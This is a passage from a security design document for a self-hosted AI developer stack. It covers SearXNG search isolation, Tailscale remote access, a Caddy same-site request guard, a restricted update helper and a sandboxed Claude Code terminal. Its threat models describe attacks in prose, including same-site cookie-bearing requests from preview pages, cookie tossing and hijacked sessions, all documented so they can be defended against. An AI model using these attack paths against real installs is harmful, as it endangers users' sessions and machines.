- **What is kept.** LiteLLM keeps its usual metadata of each search (its spend log: the search tool's name, the cost,
  the key; never the query unless `LITELLM_STORE_PROMPTS=true`). At the backend, its own retention applies:
  AgentCore Web Search serves the query inside AWS (AWS's terms forbid storing results in bulk); Tavily, Brave,
  Perplexity and your SearXNG (and the engines it asks) keep what their terms say. The built-in SearXNG keeps no
  history (its metrics off, its cache in memory, gone with the container); its log (`./stack logs searxng`, Docker's
  rotated log like the others') has its engines' errors, which can name the address an engine was asked, the query in
  it. The engines it asks keep what their terms say.

### The built-in SearXNG

The default search backend: the official SearXNG image, pinned by digest (`compose.yaml` › `searxng`, compose profile
`searxng`: started while `WEBSEARCH_SEARXNG_BUILTIN` is not `off`; off, its container is removed and never started).

- **Hardened like the stack's other services.** Its image's own user (977), a read-only file system with an in-memory
  cache and `/tmp`, no capabilities, `no-new-privileges`, 512 MB and 128 processes at most, a health check, restarted
  unless stopped. Its settings (`searxng/settings.yml`, rendered by `./stack`, mounted read-only) narrow SearXNG to
  four keyless engines and turn off what would make it fetch anything on a page's behalf: no image proxy, favicon
  resolver or autocomplete; the limiter is off (only LiteLLM reaches it) and so are its metrics. Each engine gets 4 s,
  a search 8 s at most, and LiteLLM gives up after 15 s.
- **Who reaches it.** No published port and no Caddy site: nothing outside Docker reaches it. Its one inbound network,
  `websearch`, is internal and has two members, LiteLLM and SearXNG. The web app, Open WebUI, Caddy, the browser
  terminal and its gateway, the Code page, Chat's sandbox, shared-mcp and the data services are on no network with it.
  The sandbox reaches it only the way it reaches LiteLLM: through its gateway's `/v1/messages`, where a WebSearch is
  intercepted — never `/v1/search` (the gateway forwards only Claude Code's paths). The end-to-end suite checks this
  from the terminal, the Code page's container and Chat's sandbox, and that LiteLLM gets real results from it.
- **What Home shows of it.** Home's Services list it while it is on (its state and health, like the other services),
  without any new way to it: the web app does not ask SearXNG, it reads `./stack`'s record of the containers,
  `.state/status/services.json` (each service `./stack status` lists, with Docker Compose's own words for its state
  and health, and when; mode 644, read-only in the web app like the other status files). `./stack status`, `up`,
  setup, `./stack restart` and the switch write it, and the update helper once a minute; the web app shows only
  Docker's words from it and says how old a record is once nobody rewrote it for 5 minutes. Off: the record lists no
  SearXNG, and Home no row. `./stack restart searxng` (Settings › Diagnostics too, while it is on) and `./stack logs
  searxng` work as for the other services.
- **Its way out (a decision).** It needs the internet to ask the search engines: it is on `websearch-out`, a network of
  its own with nothing else on it — the internet, as LiteLLM's default network has it. Not an egress proxy: the
  stack's one (the terminal's) exists only while the terminal is on and Settings' allow and deny lists narrow it for
  the sandbox, and a second one would be another container on every install for a service that only ever connects to
  the four hosts its settings name: SearXNG never fetches an address a request brings (LiteLLM sends a query, never a
  URL; no image proxy or favicons), and it holds no key or data of yours. Like LiteLLM, it can still reach this
  computer's address: on Linux, services listening on every address through its network's gateway; on Docker Desktop,
  Docker's host address — `host.docker.internal` and `gateway.docker.internal` point nowhere in it (TEST-NET and the
  IPv6 discard prefix), a speed bump only. It can reach LiteLLM's port, which needs a key it does not have.
- **What leaves this computer.** The query alone, to Startpage, Yahoo, Yep and Mojeek, from this computer's internet
  address: those engines see the address and the query, and may rate-limit or refuse the address after many searches (WebSearch then finds less for a while). A key
  of Tavily, Brave Search or Perplexity, or AgentCore Web Search, comes first once set up.
- **Its secret.** SearXNG's `server.secret_key` is `WEBSEARCH_SEARXNG_SECRET` in `.env` (600): 64 hex characters setup
  makes once (and `./stack up` when it is missing), kept like the stack's other generated secrets. It reaches the
  container's environment only (`SEARXNG_SECRET`), never `settings.yml` or a command line; `./stack` never prints it,
  Settings and `./stack config list` show it as set and nothing more, and a search's error text is cleaned of it before
  it is kept. Without one, the container gets SearXNG's own placeholder, which SearXNG refuses to start with.
- **Rollback.** `./stack rollback` to a version without it removes its container (by its Compose labels) and its two
  networks.

## Remote access

Off by default; `./stack remote enable tailscale` turns it on ([docs/remote.md](remote.md)). What changes:

- **Still nothing published.** A `tailscale/tailscale` container (pinned by digest, userspace networking,
  `cap_drop: ALL`, `no-new-privileges`, read-only, memory and process limits, no health/metrics listener)
  connects outbound to your tailnet and terminates HTTPS for four Tailscale Services. It forwards to Caddy's
  remote listener on port 8081; own-domain mode forwards raw TCP 443 to Caddy's TLS listener (8443). Neither is
  published, and both answer only the sidecar: it shares a dedicated Docker network (`remote`, `REMOTE_SUBNET`,
  default `10.255.255.248/29`) with Caddy alone at a fixed address (`REMOTE_SIDECAR_IP`, the subnet's last host),
  and Caddy cuts off every caller but that one address (`abort`) — including the network's gateway, through
  which host processes reach it on Linux — and trusts `X-Forwarded-*` only from it. `REMOTE_SUBNET` must be a
  /24../29 without host bits (it is substituted into compose and Caddy); it is checked, and checked for
  overlaps with other Docker networks, before every `./stack up`/`setup`. The auth key is removed from `.env` once the sidecar
  is logged in, and the container is recreated so it is gone from `docker inspect` too.
- **Only Caddy can speak for the remote site.** Caddy deletes client-sent `X-Portal-Proxy`, `X-Portal-Remote`
  and `Tailscale-User-*` headers on every site and adds `X-Portal-Proxy: <PORTAL_PROXY_SECRET>` (random, in
  `.env`; stripped before the apps). The web app honours `X-Portal-Remote` and `Tailscale-User-Login` only with
  that secret, so another container calling `portal:8000` directly is treated as local. A missing or short
  secret (under 32 characters) is regenerated by `./stack up`; the web app logs a warning at start meanwhile.
- **A separate site.** Remote site blocks delete any client-sent `X-Portal-User` and `X-Portal-Remote`, then set
  `X-Portal-Remote: 1`; the local blocks always delete it. The web app uses that marker to pick the remote
  cookie, the remote origin for its CSRF check and login redirects (https on the remote names only), and the
  remote app addresses. The apps may be framed only by the remote web app origin on the remote names.
- **Host-only cookies.** Every remote cookie is `__Host-bn_session` (`Secure`, `HttpOnly`, `SameSite=Strict`,
  `Path=/`, no `Domain`), so no other machine under `<tailnet>.ts.net` (or your domain) ever receives one; Caddy
  strips it before the apps. The web app host's cookie comes from the login; each app host gets its own through a
  **hand-off**: `/auth/handoff` (web app host, signed in, the target must be one of the three app hosts) mints a
  token — signed with `PORTAL_SECRET` under its own salt, 60 seconds, a random nonce that is accepted once (kept
  in memory until it expires), bound to one host and to the Tailscale login — and redirects to
  `https://<app host>/.bn/callback`, which Caddy forwards to the web app. The callback checks host, expiry, nonce
  and login, re-checks the session (so a sign-out in between wins), sets that host's cookie with the web app
  session's start time (same 30-day end, same `not_before` revocation) and redirects to a path on the same host
  only. Responses carrying tokens are `no-store` with `Referrer-Policy: no-referrer`; tokens are never logged.
- **Your Tailscale login.** Tailscale deletes client-sent `Tailscale-User-*` headers and adds
  `Tailscale-User-Login` for devices signed in as a user (also on Services traffic, per its source). With
  `TAILSCALE_ALLOWED_LOGIN` set, the web app requires it: a remote request without it or with another login is
  refused (login page, sign-in, hand-off and every app request), and remote sessions are bound to it. Tagged
  devices get no header and are therefore refused; `./stack remote status` says what it saw. Left blank, the
  password is the only gate for any device your tailnet policy admits (`enable`, `status`, `test` warn). In
  own-domain mode TLS ends at Caddy, so the header cannot exist (Caddy deletes client copies): the tailnet grant
  and the password are the gates, and there is no login binding.
- **Your tailnet policy decides who connects.** The printed grant limits access only if the policy has no
  allow-all rule (a new tailnet's default allows everything); remove or narrow it.
- **Hand-off tokens** also carry the password fingerprint (a new `PORTAL_PASSWORD` voids them) and are refused
  if minted before the web app last started (their nonces are kept in memory). A browser that keeps refusing an
  app host's cookie gets an explanation after four hand-offs a minute instead of a redirect loop.
- **App cookies.** Open WebUI keeps `WEBUI_AUTH_COOKIE_SECURE=false` (the local site is http); Caddy appends
  `Secure` to every cookie the apps set on the remote https site. The automatic sign-in to Admin and Files sets its
  cookies there itself, all `Secure` ([above](#automatic-sign-in-to-admin-and-files)).
- **Own-domain token.** `CLOUDFLARE_API_TOKEN` should have Zone:Read + DNS:Edit for one zone only (ideally a
  dedicated subzone): a leaked token can rewrite that zone's DNS until revoked. See docs/remote.md.
- **One site.** All remote names are one *site* for browsers — every Service of a tailnet (`ts.net` is on the
  public suffix list, so `<tailnet>.ts.net` is the registrable domain), or everything under your domain — and
  `SameSite=Strict` cookies go with requests from anywhere on it. Every app host therefore refuses other hosts'
  script requests ([the same-site guard](#the-same-site-guard)), and the Code page's previews over remote access, which
  would put sandbox content on that site, are off unless you turn them on.

## The same-site guard

`SameSite=Strict` keeps a session cookie out of requests from other *sites*, not from other *hosts of the same
site* — and DevOS ADE's hosts share one: `*.devos-ade.localhost` here (`localhost` is not on the public suffix
list, so a `.localhost` name's last two labels are its site), every Service of a tailnet over Tailscale (`ts.net` is on
it: the whole `<tailnet>.ts.net` is one site, the remote preview host and your other machines' web apps included), and
everything under your domain in own-domain mode. A page on any of those hosts could send requests to the web app, Chat,
Admin, Files, the terminal or the Code page that carry your cookies — form posts, `no-cors` fetches, WebSockets — and,
where an app's CORS answers its `Origin` (Open WebUI's default is `*`; DevOS ADE limits it to Chat's own origin),
read the answers. The remote preview host shows whatever the sandbox serves, so over remote access this is not
hypothetical: `tests/e2e/remote/run.sh` shows a preview reading a stand-in Chat's API (permissive CORS, like Open
WebUI's default) and posting a form to it as you once the guard is taken out.

So every app host — here and on the remote sites — starts with `not_from_preview` (`caddy/Caddyfile`), before the
web app's check and before the app:

- [x] **A preview's `Origin` is refused**: any host under `PREVIEW_DOMAIN` here, `REMOTE_PREVIEW_HOST` remotely — its
  fetches, form posts and WebSockets, also from a browser that sends no `Sec-Fetch-*` headers (Safari before 16.4).
- [x] **An opaque origin is refused**: `Origin: null` unless `Sec-Fetch-Site: same-origin`. A sandboxed frame without
  `allow-same-origin`, or a `data:` page, that a preview opens has no origin of its own: its requests say
  `Origin: null` and `Sec-Fetch-Site: cross-site`, yet a browser may still send the site's cookies with them (the frame
  tree decides). None of DevOS ADE's requests between its hosts sends `null`; an app's own page with
  `Referrer-Policy: no-referrer` posting to itself sends `null` with `same-origin`, which passes. It also closes the
  gap of a browser without `Sec-Fetch-*` posting a form with `no-referrer`. Every method is refused, `GET` too: an app
  whose CORS answers `null` with credentials (Starlette's `*` with cookies does) would otherwise let such a frame read
  it. `tests/e2e/remote/run.sh` checks it in Chromium, Firefox and WebKit.
- [x] **From another host of the same site (`Sec-Fetch-Site: same-site`, which no page can set), only page loads and
  plain assets pass**: `GET`/`HEAD` with `Sec-Fetch-Mode: navigate` (a link, a frame, a redirect) or `no-cors` (an
  image, a style sheet, a classic script — answers no page can read). Everything else is refused: `fetch` and XHR
  (no reading another host's answers, even where its CORS would allow it), WebSockets, and every `POST`, `PUT`,
  `DELETE` … (no changing anything). The stack's own traffic between its hosts is exactly such page loads and assets:
  the web app frames the apps, the hand-offs (`/auth/handoff`, `/.bn/callback`, the Code page → terminal and → preview
  hand-offs) are redirects, and the unlock and sign-in pages load the web app's logo and style sheet; each app's own
  requests are same-origin. The e2e suite runs every app's flows with the guard on (here the stack's hosts are
  same-site with each other), and `browser/same-site-guard` sends fetches, a no-cors `POST` and a form post from a page
  of another host of the site with no policy of its own (Caddy's `/caddy-health` answer on such a name) to the other hosts — each with
  the session cookie, each refused; from the Chat page, Chat's own policy stops them — and a style sheet from the web app
  — before they are sent, while an image of Open WebUI's own loads.
- [x] **A refusal says so**: `403` with a body naming the guard and `X-Bn-Refused` (shown in the browser's developer
  tools). Requests without `Sec-Fetch-Site` (curl, `./stack`, old browsers) and requests from other sites are left to
  what handled them before — the cookies' `SameSite`, the web app's own `Origin` checks, the apps' own.

Remaining risks:
- **A page load is still a page load — with your cookies, by design.** Page loads and plain `no-cors` `GET`s from the
  same site carry the site's `SameSite` cookies; that is what lets the web app frame the apps. So a preview (or another
  same-site page) can open DevOS ADE's pages in a frame or a tab and load their images: the pages refuse to be framed
  by anything but the web app (and the Code page for the terminal), and nothing changes on a `GET` except the automatic
  sign-in to Admin and Files (`/.bn/sso`): a preview loading it over and over spends that session's sign-in budget (a
  nuisance: the app's own sign-in form still works). Open WebUI's sign-out (v0.12.0, the pinned version) is a `POST`,
  which the guard refuses, so a preview cannot sign you out of Chat.
- **Cookie tossing** across the site: a same-site page's script can set cookies for the parent (`<tailnet>.ts.net`,
  your domain). It cannot touch the `__Host-` cookies; see [docs/remote.md](remote.md#cookies-stay-on-their-own-host).
  It can also fill the parent with cookies until requests to every host of the site are too large; clearing that
  site's cookies in the browser recovers (on Tailscale that means all of `<tailnet>.ts.net`, which signs you out of
  your other tailnet apps too: [docs/remote.md](remote.md#previews-of-dev-servers-over-remote-access) has the steps).
- **Your other apps on the same site are not guarded by it.** The guard protects DevOS ADE's six hosts; Grafana, Home
  Assistant or a NAS page on the same tailnet (or under the same domain) get no such protection from a preview — which
  is why previews over remote access are off unless you turn them on.

## The update helper

Setup asks *Turn on one-click updates from Home? (Y/n)* (default yes), and so does the next interactive
`./stack update` of an install without it; a "no" (or `./stack helper uninstall`) is remembered in
`.state/helper-declined` and not asked again. `--yes` runs install it only with `DEVOS_ADE_HELPER=1`;
`./stack helper install` works any time. It gives Home one-click **Update**, **Rollback** and **Clean up**
buttons, and optional **automatic updates**, without giving the web app Docker access or a shell. The web app
cannot install it itself (that would need exactly the access it must not have), hence the one terminal step.

**How it works.** The web app stays read-only, with no Docker socket. For a button click it writes one small file,
`.state/requests/req-<nonce>.json` = `{"action": …, "requested_at": …, "nonce": …}`, into the only folder it may
write for this purpose (Settings and Diagnostics add `cfg-<nonce>.req` and `act-<nonce>.json`: [Settings](#settings)). The helper is a user-level launchd agent (macOS, `~/Library/LaunchAgents/io.devos-ade.helper.<project>.plist`)
or systemd user unit (Linux, `~/.config/systemd/user/devos-ade-helper-<project>.service`). It runs as you,
outside Docker, polls that folder every 3 seconds, and runs **only** `./stack update --yes`, `./stack rollback
--yes` or `./stack clean --yes` in its own checkout, or `./stack helper auto on|off` for the automatic-updates
switch (it writes `AUTO_UPDATE` to `.env`; nothing else). It reports progress in `.state/status/helper-status.json`
and a heartbeat in `.state/status/helper.json`; both are read-only in the web app (as is
`.state/status/terminal-job.json`, the record a `./stack` command run in a terminal leaves for Home). Once a minute it
also writes `.state/status/services.json` again (one `docker compose ps`: each service's state and health, for Home's
Services; [the built-in SearXNG](#the-built-in-searxng)). After each update, rollback or
clean it exits and launchd/systemd start it again (so it runs the code an update brought); after a crash it is
**not** restarted (`KeepAlive` → `SuccessfulExit`, `Restart=on-success`).

**What it can do:** exactly what you could do by typing those commands in this checkout, plus, while you have
automatic updates on, `./stack update --yes` for a new release at night. **What it cannot do:** run any other
command or arguments (`--to`, `--hour`, `restore <dir>`, `uninstall`, …), act on another checkout, read what the
request says beyond the three fields, or run as root.

**Checklist (each point is tested):**

- [x] **Allowlist.** The action must be `update`, `rollback`, `clean`, `auto-on` or `auto-off`. The request must
  match one strict one-line JSON format (no extra fields), be at most 512 bytes and be named `req-<32 hex>.json`
  with the same nonce inside. The switch cannot set the hour: that is `./stack helper auto on --hour N` in a
  terminal.
- [x] **Fresh and single-use.** A request older than 2 minutes, or dated in the future, is refused. Each nonce
  is used once; the helper keeps the last 1000 in its private `.state/helper/nonces`.
- [x] **No tricks with the file.** The helper first *moves* the request into a fresh private folder
  (`.state/helper/inbox/r.XXXXXX`, under a 700 folder that is not mounted anywhere), so the web app cannot swap
  it afterwards. Then it refuses symlinks and anything that is not a regular file (so the one bounded read that
  follows cannot block), files it cannot read (reported as "unreadable", never as a size problem), and files
  owned by anyone but you or the web app's container user on Linux: uid 10102, or under rootless Docker the host
  uid it maps to (read from `/etc/subuid`); `HELPER_PORTAL_UID` in `.env` overrides both.
- [x] **No surprises in your checkout.** If tracked files have local changes, the helper refuses (like
  `./stack update` itself) and says so on Home. It refuses an **update** of a checkout that follows a branch
  (that would install whatever the branch has now, not a release) unless `DEVOS_ADE_HELPER_ALLOW_BRANCH=1`
  is in `.env`.
- [x] **One at a time.** `./stack update`, `rollback`, `clean`, `restore` and `setup` take the lock
  `.state/lock/` (owner pid and command; a lock whose process is gone, or whose pid now belongs to a program other than ./stack, is moved aside and taken over). While a terminal command
  holds it, the helper answers "Busy" instead of starting.
- [x] **Fresh authentication.** The web app accepts a request only with a valid session, `X-Requested-With`, an
  `Origin` of the web app itself, **and the web app password typed again**. Wrong passwords there count toward the
  same lock-out as the login form: five in a row lock *both* the login and the buttons for a while (up to five
  minutes), also for you.
- [x] **Rate limits, twice.** The web app accepts at most one request every 30 seconds and 6 an hour, nothing new
  while a job is running, and a rollback only when there is an update to roll back. Those limits only stop a
  hijacked browser session. The helper enforces its own, which also hold if the web app container itself is
  compromised: jobs at least 60 seconds apart, at most 12 a day, and at most one rollback per recorded update
  (state in `.state/helper/`).
- [x] **Remote access.** Requests marked as remote (`X-Portal-Remote: 1`) are refused unless
  `REMOTE_ADMIN_ACTIONS=true` is in `.env`; the default is off. Caddy deletes any client-sent copy of that header
  on every site, and only the remote site blocks of `./stack remote` (`caddy/remote-*.caddy`, reachable only
  through the Tailscale sidecar) set it. An SSH tunnel or your own reverse proxy to `127.0.0.1` counts as local,
  so protect those yourself.
- [x] **Permissions.** `.state/` is 700. `.state/requests/` is 700 on macOS, and 2770 (setgid, group
  `PORTAL_GID`, your primary group; under rootless Docker group 0 in the container, which is your group on the
  host) on Linux. Request files are 640, so on Linux you read them through that group while they belong to the
  web app's uid. The helper's logs (`.state/helper/last-<action>.log`) are 600; its service log
  `.state/helper/helper.log` is 600 and trimmed to 200 KB when it passes 1 MB.
- [x] **Bounded reads that never block.** Everything the helper and `./stack` read from folders the web app can write
  is read with a size cap (requests 513 bytes, settings requests 8 KB, diagnostics 513 bytes, the release check's
  answer 256 bytes). Requests are first moved into the helper's private folder and checked to be regular files;
  settings and diagnostics requests are then read like `latest.txt` below. The release check's answer (`latest.txt`) is opened
  with `O_NONBLOCK | O_NOFOLLOW` and checked to be a regular file on the open handle (perl; without perl, the same
  checks by path and a read ended after 2 seconds), so a FIFO, device or symlink put there, even swapped in after a
  check, cannot stall or redirect the helper. The helper reads it only inside the automatic-update window, once per
  window, and only with automatic updates on.
- [x] **Preparing a release ahead (`UPDATE_PREPARE`, on by default) changes nothing the running stack uses.** The helper's
  prepare (`lib/prepare.sh`) fetches origin's release tags as the automatic update does (ssh in batch mode, a time limit),
  makes the checks `./stack update` makes (the newest release tag, not behind HEAD, `git verify-tag` when
  `UPDATE_REQUIRE_SIGNED_TAGS=true`), unpacks the commit with `git archive` into `.state/update/prepare/src` (HEAD and the
  working tree stay; the folder and a private copy of `.env`, mode 600, are removed when the run ends), and builds its images
  from there under the Compose project `<project>-prep` and downloads the images its compose files pin by digest. It runs the
  checkout's own scripts over the new release's files as data; no script of the new release runs (building its Dockerfiles is
  what the update does). It never creates, moves or removes a `<project>/…:local` or `:previous` name, starts or stops a
  container, writes `.env` or the update record, or takes the stack lock; it ends when another `./stack` command takes it.
  Clean-up removes only names of `<project>-prep` and downloads it made that no container, other checkout or snapshot uses
  (never forced). One release at a time, one image at a time, only while the processors are less than 80% in use (paused
  between steps from 90%; the time spent waiting for the disk counts as idle).
- [x] **Automatic updates: off by default, releases only, once each.** The switch on Home is a request like the
  others (password again, `REMOTE_ADMIN_ACTIONS`, both sets of rate limits, refused while `.state/lock/` is held,
  since setup writes `.env` too); its result is reported with the switch and never replaces the last job on Home.
  When `AUTO_UPDATE=on`, the helper runs the same `./stack update --yes` (backup first) within three hours from
  `AUTO_UPDATE_HOUR` (default 3, this computer's local time), within its own limits (one job a minute, 12 a day),
  and only when all of these hold: this checkout is detached at an exact release tag (as `install.sh` leaves it;
  never a branch, whatever `DEVOS_ADE_HELPER_ALLOW_BRANCH` says); the last update finished (an unfinished one waits
  for Update now or Roll back); the web app's daily check (`latest.txt`, read once per window as above) names a
  release newer than the installed version; and the newest release tag of **origin** after fetching it (this
  project's GitHub repository for an `install.sh` install) is exactly that version. So it fetches only what a manual
  `./stack update` would fetch, release tags of the same repository with the same trust (and
  `UPDATE_REQUIRE_SIGNED_TAGS=true` applies to it the same way). `latest.txt` is written by the web app, so it is only
  a trigger: a version that is not origin's newest release tag is never installed. The fetch cannot ask for a
  password or hang (ssh in batch mode, a connect timeout, and the whole fetch ended after two minutes). Each release
  is tried at most once (`.state/helper/auto-last`, written before the job starts; if it cannot be written, the job
  does not start): one that failed, was interrupted (a job the helper finds unfinished at start, with no `./stack`
  command holding the lock, is marked so), or that you rolled back, also with your own `./stack rollback` (which
  records the version it left), is not installed again automatically; a newer release is. It skips the night
  (`.state/helper/auto-skip`, shown on Home) when a job or a terminal `./stack` command runs, the checkout has local
  changes, Docker or the stack is stopped (it never starts a stack you stopped), or origin cannot be reached. While
  an update or rollback runs, the helper keeps the computer from sleeping (`caffeinate` on macOS, `systemd-inhibit`
  on Linux); it never wakes it. Turn automatic updates off on Home, with `./stack helper auto off`, or
  `AUTO_UPDATE=off` in `.env`; `./stack helper uninstall` stops everything.
- [x] **Easy to turn off.** `./stack helper uninstall` removes the agent or unit; `./stack uninstall` does too, and
  so does a `./stack rollback` to a version that has no helper. Without the helper, the buttons disappear (the
  web app only offers them while the heartbeat is fresh; Home then shows the one command that turns them on) and
  `./stack update` keeps working in a terminal.

**Threat model.** Someone who takes over the web app container, or steals a session *and* the password, can at
most ask for an update to the newest release, a rollback to the recorded previous version, an image clean-up, or
switch automatic updates on or off, within the helper's limits above. Switched on, automatic updates install
only origin's newest release tag, once, at night: the same as asking for that update. Each of these is something
you can already do, and each is backed up or reversible: update takes a backup first, rollback takes one before it restores, and clean keeps the previous
version. They cannot choose a version, a backup or a command. The worst they can cause is a few minutes of
downtime, at most twelve times a day. Apart from the requests, the only file the helper reads from the web app is the
release check's `latest.txt`: inside the automatic-update window, once, without blocking, and only as a trigger (see
above). Its own code is the checkout's: whoever can change your checkout could already run anything as you (see Code provenance below).

**Remote access.** `portal/portal/admin.py` has the hooks: `is_remote()` (which requests count as remote),
`remote_allowed()` (the `REMOTE_ADMIN_ACTIONS` switch) and `fresh_auth_required()` (always true today; stricter
rules for remote requests can go there). Remote access itself: [Remote access](#remote-access) below.

**macOS note.** launchd agents cannot read folders under `~/Documents`, `~/Desktop` or `~/Downloads` without
Full Disk Access. Keep the checkout elsewhere (the installer's default is fine) if you use the helper.

**Linux note.** The unit file cannot safely carry a folder name with a double quote, a backslash or a control
character; `./stack helper install` refuses such a path. `%` and `$` are escaped (checked with
`systemd-analyze verify`).

## The browser terminal

`./stack terminal enable` puts Claude Code and a shell into the web app's Terminal tab. Earlier versions refused to
offer this at all: a shell in the browser is one stolen session away from running commands. It is now offered as a
**sandbox** with the checks below, so a stolen session cookie alone opens nothing, and what a successful attacker
reaches is the container — with the three exceptions under *Threat model*.

- [x] **On by default, as the Code page's sandbox (since the release after v0.9.0).** Setup — and `./stack update`
  on an install that never chose (`CODE_ENABLED` blank or absent in `.env`) — turns the terminal and the Code page
  on, with the workspace `~/devos-ade-workspace`, or `~/bedrock-now-workspace` on an install that already has it
  (created with mode 700 and checked like any other: below). What
  that adds to a default install, and what it does not:
  - *Adds:* a container running Claude Code and a shell, as your user id, that can read and write that one folder,
    spend its own key (`claude-code-terminal`, `BUDGET_TERMINAL`: $50 a month by default) and reach public internet
    addresses through its egress proxy (ports 80, 443 and 22) — not this computer's own services, your local network
    or private addresses, which the proxy refuses (*Out* below). Settings › Claude Code › *Sandbox internet access*
    (`TERMINAL_EGRESS`) turns the internet off, or opens this computer's services too (`host`, as v0.10.0 did). And two
    more host names on `127.0.0.1` behind the web app (`terminal.` and `code.`), each needing the web app session
    **and** the web app password again (12 hours per browser). Anything that later opens the workspace on your
    computer runs what Claude wrote there (threat 1).
  - *Does not add:* nothing listens beyond `127.0.0.1`; no access over remote access (`REMOTE_TERMINAL` stays off
    unless you set it, and it is not a Settings switch); no Bypass permissions or Auto mode (each off until allowed
    from this computer); no remote previews; no other folder of yours, no Docker socket, no LiteLLM master key or
    `devos-claude`'s key in the sandbox; the Code page's default mode asks before every command and file change.
  - *Kept:* an explicit `CODE_ENABLED=false` or `TERMINAL_ENABLED=false` is never turned on again;
    `./stack code disable` (Settings › Claude Code › Off, from anywhere) or `./stack terminal disable` writes it. A
    folder that cannot be created or is refused leaves both off (setup says why and goes on); an image that does not
    build is turned off again and tried once more at the next setup or update, then no more (`./stack code enable`
    turns it on); `./stack rollback` of the update that turned them on turns them off again, keeping a switch you
    turned off since. `TERMINAL_EGRESS` keeps its default (internet, public addresses only: Claude Code needs npm, pip,
    git and documentation).
  - *Unattended:* an update nobody watched (Home's **Update now** or the nightly automatic update, both run by the
    update helper without a terminal) that turns them on leaves a one-time item in Activity (the web app's bell) — the
    workspace folder and whether the sandbox has internet, **Keep** or **Turn off** — besides the line in the update's
    *What's new*.
    Headless or scripted installs (`--yes` on a server) that should not run it put `CODE_ENABLED=false` (or
    `TERMINAL_EGRESS=off`) into `.env` before the first setup ([README](../README.md#quickstart)).

- [x] **Not a shell on your computer.** ttyd runs `tmux` in its own container (`terminal/`, built locally; base
  image pinned by digest, Claude Code by version and SHA-512 in `terminal/claude-code/package-lock.json`, ttyd's
  binary by SHA-256 for amd64 and arm64). It runs as your user id (not root), with `cap_drop: ALL`,
  `no-new-privileges`, a read-only image, a 1 GB in-memory `/tmp`, 4 GB of memory (`TERMINAL_MEM_LIMIT`) and
  1024 processes at most. No Docker socket, no host network, no published port.
- [x] **One folder of yours.** The only host folder it sees is `TERMINAL_WORKSPACE` (at `/workspace`; Docker never
  creates it). `./stack terminal enable` resolves symlinks to the on-disk path (the external `/bin/pwd -P`, which
  gives the real spelling on macOS's case-insensitive disks) and refuses — comparing without regard to case on
  macOS — `/`, system folders (where the Docker socket lives), `/Volumes`, `/mnt` and `/media` themselves (every
  mounted disk; a folder on one is fine), your home folder itself or any folder around it,
  hidden folders directly in your home folder (`~/.ssh`, `~/.aws`, `~/.docker` …), `~/Library` (keychains, app
  data; only its iCloud Drive folder, `~/Library/Mobile Documents`, is allowed), the DevOS ADE folder and
  anything around or inside it (its `.env` holds every secret), a temporary folder itself (`/tmp`, `/var/tmp`,
  `/dev/shm`, a Mac's `/private/var/folders/…/T` and the folders above it: programs keep their UNIX sockets there, and
  a socket is a way to run commands on this computer — a folder of yours inside one stays fine), a path through a
  folder of sockets (`tmux-<uid>`, ssh-agent's `ssh-<random>`, `.X11-unix` …), and paths `.env` cannot hold. Every
  `./stack up`, setup and update checks the folder again (it may have become a symlink since): a refused or
  missing one leaves the terminal out of that run, with the reason; a socket in it (down to 3 levels) is said. Its default, `~/devos-ade-workspace` (`~/bedrock-now-workspace` on an install that already has it), is
  created with mode 700. `TERMINAL_*` values from your shell are ignored (`dc()` drops them): only `.env` decides
  what is mounted. Claude Code's own settings and history live in the `terminal-home` volume (not part of
  `./stack backup`).
- [x] **Its own key.** It holds `claude-code-terminal`, a LiteLLM key of its own with its own monthly budget
  (`BUDGET_TERMINAL`, $50: `./stack config set BUDGET_TERMINAL`, in Settings → Spending & budgets; a meter on Home, a
  line in `./stack costs`), never the `claude-code` key of
  `devos-claude` on your computer, the master key, the web app password or AWS credentials. The key itself may
  call only Claude Code's LiteLLM routes — `/v1/messages` (with `…/count_tokens`), `/v1/models`, `/key/info`,
  `/model/info` (LiteLLM's `allowed_routes`, set when the key is made and again at every enable, setup and update,
  so older keys get it too): wherever the sandbox reaches LiteLLM, its pass-through, `/v1/chat/completions` and the
  rest answer 403. Delete the key in Admin to cut the terminal off without touching anything else
  (`./stack terminal enable` makes a new one). **Models:** no LiteLLM key of the stack (`claude-code`,
  `claude-code-terminal`, `open-webui`) has a list of allowed models — each may use every model LiteLLM serves, the
  catalog's enabled ones and the enabled OpenRouter models, within its budget — so Settings › Claude Code › Models
  (`CODE_MODELS`) is a list for the pickers, not a limit, and changes no key (budgets unchanged). What the sandbox
  learns of the models comes from `/model/info`, which it could already read: per chat model a name, its vendor, how
  it works with Claude Code and whether that list includes it (`bn_*` keys of LiteLLM's model_info, rendered by
  `./stack` from the catalog) — no secret.
- [x] **LiteLLM's one hook.** `lib/litellm-hooks/bn_hooks.py` (part of the repository; `./stack` copies it into
  LiteLLM's read-only config folder whenever it renders the config, which names it in `litellm_settings.callbacks` only
  while the source is there) runs before every request of every key: it lowers `max_tokens` (and a thinking budget that
  no longer fits) to the model's limit from `litellm/code-models.tsv`, which `./stack` writes next to the config
  (Bedrock's Llama refuses more than 8,192; Claude Code asks for 32,000), and for another vendor's model on Bedrock it
  leaves out the system messages that hold nothing but Claude Code's running token count (`<total_tokens>N tokens
  left</total_tokens>`). It changes nothing else (no other message, nothing of yours), reads no secret, makes no
  network call, and any problem in it leaves the request as it came. `./stack rollback` to a version without
  it takes the `callbacks:` line out of the running config before the checkout (that version starts LiteLLM with it).
- [x] **Model names are data.** A name from OpenRouter's list reaches LiteLLM's config, `devos-claude --models`,
  Claude Code's `/model` menu and the pages: C1 controls (U+009B is a terminal's CSI), U+2028/U+2029, bidi embeddings,
  overrides and isolates, zero-width marks, U+FEFF and U+FFFE/U+FFFF are dropped where the list is read
  (`or_classify`), again wherever `litellm/code-models.tsv` is read, and in the terminal's own reading of `/model/info`;
  LiteLLM's config gets a name only when it is plain ASCII, and a rendered config that is not valid YAML (UTF-8, no
  control character YAML refuses; parsed too where a python3 with PyYAML is) is never put in place — the previous one
  stays, so a model name can never stop LiteLLM.
- [x] **Inside the stack: one neighbour, a few paths.** Its network `terminal` is internal and holds only the
  container and its gateway, a second minimal Caddy (`terminal-gateway`, the main Caddy's pinned image, read-only,
  no capabilities but binding, no admin API, no published port). The gateway listens there only on `:8091`
  (`bind gateway`) and forwards exactly what Claude Code and the terminal's `devos-claude` use: LiteLLM's
  `/v1/messages` (and `…/count_tokens`), `/v1/models`, `/key/info`, `/model/info`, `/health/liveliness`, and
  shared-mcp's `/mcp` — each still needing the terminal's key or `SHARED_MCP_TOKEN`. Everything else is 404 there:
  LiteLLM's admin UI and management API (`/key/generate` …), its spend logs, and its `/bedrock/…` pass-through,
